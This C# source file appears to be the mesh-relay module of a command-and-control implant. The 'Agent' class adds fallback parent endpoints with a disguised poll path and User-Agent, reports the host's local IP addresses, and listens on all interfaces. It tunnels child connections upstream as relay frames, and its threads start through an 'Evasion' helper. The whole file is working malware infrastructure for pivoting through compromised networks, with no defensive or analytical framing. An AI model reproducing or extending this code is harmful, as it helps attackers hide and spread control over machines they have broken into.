// F6 C# mesh：静态候选父接入 EndpointPool；作为父节点监听并转发 MSG_RELAY；REGISTER 上报 relay。
using System;
using System.Collections;
using System.Collections.Generic;
using System.Net;
using System.Net.NetworkInformation;
using System.Net.Sockets;

namespace Yj
{
    public partial class Agent
    {
        readonly object _meshLock = new object();
        readonly Dictionary<string, TcpClient> _meshChildren = new Dictionary<string, TcpClient>();
        List<Endpoint> _meshRuntime = new List<Endpoint>();
        int _meshActive = 0;
        bool _meshStarted = false;
        TcpListener _meshListener = null;

        List<Endpoint> ApplyMeshEndpoints(List<Endpoint> eps)
        {
            var baseEps = new List<Endpoint>(eps ?? new List<Endpoint>());
            string mode = Cfg.MeshMode ?? "off";
            if (mode != "auto" && mode != "relay_only") return baseEps;
            var seen = new HashSet<string>();
            foreach (Endpoint e in baseEps) seen.Add((e.Host ?? "") + ":" + e.Port);
            var cands = new List<Endpoint>();
            if (Cfg.MeshParentCandidates != null)
            {
                foreach (string[] row in Cfg.MeshParentCandidates)
                {
                    if (row == null || row.Length < 2) continue;
                    string host = (row[0] ?? "").Trim();
                    int port = 0;
                    int.TryParse(row[1], out port);
                    if (host.Length == 0 || port <= 0 || port > 65535 || port == Cfg.RelayPort) continue;
                    string key = host + ":" + port;
                    if (!seen.Add(key)) continue;
                    var e = new Endpoint();
                    e.Id = "mesh-" + cands.Count;
                    e.Priority = 60 + cands.Count;
                    e.Transport = "tcp"; e.Mode = "session"; e.Host = host; e.Port = port;
                    e.UriPoll = string.IsNullOrEmpty(Cfg.UriPoll) ? "/api/v1/status" : Cfg.UriPoll;
                    e.UserAgent = Cfg.UserAgent ?? "";
                    cands.Add(e);
                    if (cands.Count >= 16) break;
                }
            }
            lock (_meshLock)
            {
                foreach (Endpoint re in _meshRuntime)
                {
                    string key = (re.Host ?? "") + ":" + re.Port;
                    if (!seen.Add(key)) continue;
                    cands.Add(re.Clone());
                    if (cands.Count >= 16) break;
                }
            }
            if (mode == "relay_only") return cands;
            if (Cfg.MeshPreferRelay)
            {
                cands.AddRange(baseEps);
                return cands;
            }
            baseEps.AddRange(cands);
            return baseEps;
        }

        void SetMeshRuntimeParents(object raw)
        {
            var outl = new List<Endpoint>();
            IList items = raw as IList;
            if (items != null)
            {
                int n = Math.Min(items.Count, 16);
                for (int i = 0; i < n; i++)
                {
                    Dictionary<string, object> d = items[i] as Dictionary<string, object>;
                    if (d == null) continue;
                    string host = TermStr(d, "host");
                    long port = 0;
                    object pv;
                    if (d.TryGetValue("port", out pv)) RuntimeStore.TryLong(pv, out port);
                    if (host.Length == 0 || port < 1 || port > 65535) continue;
                    var e = new Endpoint();
                    e.Id = "mesh-r-" + outl.Count;
                    e.Priority = 70 + outl.Count;
                    e.Transport = "tcp"; e.Mode = "session"; e.Host = host; e.Port = (int)port;
                    e.UriPoll = string.IsNullOrEmpty(Cfg.UriPoll) ? "/api/v1/status" : Cfg.UriPoll;
                    e.UserAgent = Cfg.UserAgent ?? "";
                    outl.Add(e);
                }
            }
            lock (_meshLock) _meshRuntime = outl;
        }

        Dictionary<string, object> MeshRelayInfo()
        {
            var d = new Dictionary<string, object>();
            var addrs = new List<object>();
            if (Cfg.RelayPort > 0)
            {
                try
                {
                    foreach (NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces())
                    {
                        if (ni.OperationalStatus != OperationalStatus.Up) continue;
                        foreach (UnicastIPAddressInformation ua in ni.GetIPProperties().UnicastAddresses)
                        {
                            if (ua.Address.AddressFamily != AddressFamily.InterNetwork) continue;
                            string s = ua.Address.ToString();
                            if (!s.StartsWith("127.") && !addrs.Contains(s)) addrs.Add(s);
                        }
                    }
                }
                catch (Exception) { }
            }
            d["port"] = (long)Cfg.RelayPort;
            d["addrs"] = addrs;
            d["load"] = (long)_meshActive;
            d["max_children"] = (long)Cfg.MeshMaxChildren;
            d["max_hops"] = (long)Cfg.MeshMaxHops;
            d["can_relay"] = Cfg.RelayPort > 0;
            return d;
        }

        void StartMeshRelay()
        {
            if (Cfg.RelayPort <= 0) return;
            lock (_meshLock)
            {
                if (_meshStarted) return;
                _meshStarted = true;
            }
            var th = Evasion.Bg(delegate ()
            {
                TcpListener listener = null;
                try
                {
                    listener = new TcpListener(IPAddress.Any, Cfg.RelayPort);
                    listener.Start();
                    _meshListener = listener;
                    Log("mesh relay listen :" + Cfg.RelayPort);
                }
                catch (Exception ex) { Log("mesh relay listen failed: " + ex.Message); return; }
                while (Running && object.ReferenceEquals(_meshListener, listener))
                {
                    TcpClient c = null;
                    try { c = listener.AcceptTcpClient(); }
                    catch (Exception) { break; }
                    string rid = "r" + Guid.NewGuid().ToString("N").Substring(0, 8);
                    bool full = false;
                    lock (_meshLock)
                    {
                        if (_meshActive >= Cfg.MeshMaxChildren) full = true;
                        else
                        {
                            _meshChildren[rid] = c;
                            _meshActive++;
                        }
                    }
                    if (full) { try { c.Close(); } catch (Exception) { } continue; }
                    TcpClient cap = c;
                    var rt = Evasion.Bg(delegate () { MeshChildReader(rid, cap); }, null);
                    rt.IsBackground = true;
                    rt.Start();
                }
            }, null);
            th.IsBackground = true;
            th.Start();
        }

        void MeshSend(Dictionary<string, object> body)
        {
            TcpTransport tcp = Tr as TcpTransport;
            if (tcp == null) return;
            tcp.SendFrame(Proto.Envelope(Proto.MSG_RELAY, body, 0));
        }

        void MeshChildReader(string rid, TcpClient client)
        {
            try
            {
                NetworkStream ns = client.GetStream();
                var open = new Dictionary<string, object>();
                open["rid"] = rid; open["action"] = "open";
                MeshSend(open);
                byte[] buf = new byte[16384];
                while (Running)
                {
                    int n = ns.Read(buf, 0, buf.Length);
                    if (n <= 0) break;
                    byte[] data = new byte[n];
                    Buffer.BlockCopy(buf, 0, data, 0, n);
                    var d = new Dictionary<string, object>();
                    d["rid"] = rid; d["action"] = "data"; d["data"] = data;
                    MeshSend(d);
                }
            }
            catch (Exception) { }
            try
            {
                var cl = new Dictionary<string, object>();
                cl["rid"] = rid; cl["action"] = "close";
                MeshSend(cl);
            }
            catch (Exception) { }
            MeshDropChild(rid);
        }

        void MeshDropChild(string rid)
        {
            TcpClient c = null;
            lock (_meshLock)
            {
                if (_meshChildren.TryGetValue(rid, out c))
                {
                    _meshChildren.Remove(rid);
                    if (_meshActive > 0) _meshActive--;
                }
            }
            if (c != null) { try { c.Close(); } catch (Exception) { } }
        }

        void HandleMeshRelay(Dictionary<string, object> body)
        {
            string rid = TermStr(body, "rid");
            string act = TermStr(body, "action");
            TcpClient c = null;
            lock (_meshLock) _meshChildren.TryGetValue(rid, out c);
            if (c == null) return;
            if (act == "data")
            {
                try
                {
                    byte[] data = body.ContainsKey("data") ? body["data"] as byte[] : null;
                    if (data != null && data.Length > 0) c.GetStream().Write(data, 0, data.Length);
                }
                catch (Exception) { MeshDropChild(rid); }
            }
            else if (act == "close") MeshDropChild(rid);
        }

        void CloseMeshRelayChildren()
        {
            List<string> rids;
            lock (_meshLock) rids = new List<string>(_meshChildren.Keys);
            foreach (string rid in rids) MeshDropChild(rid);
        }
    }
}
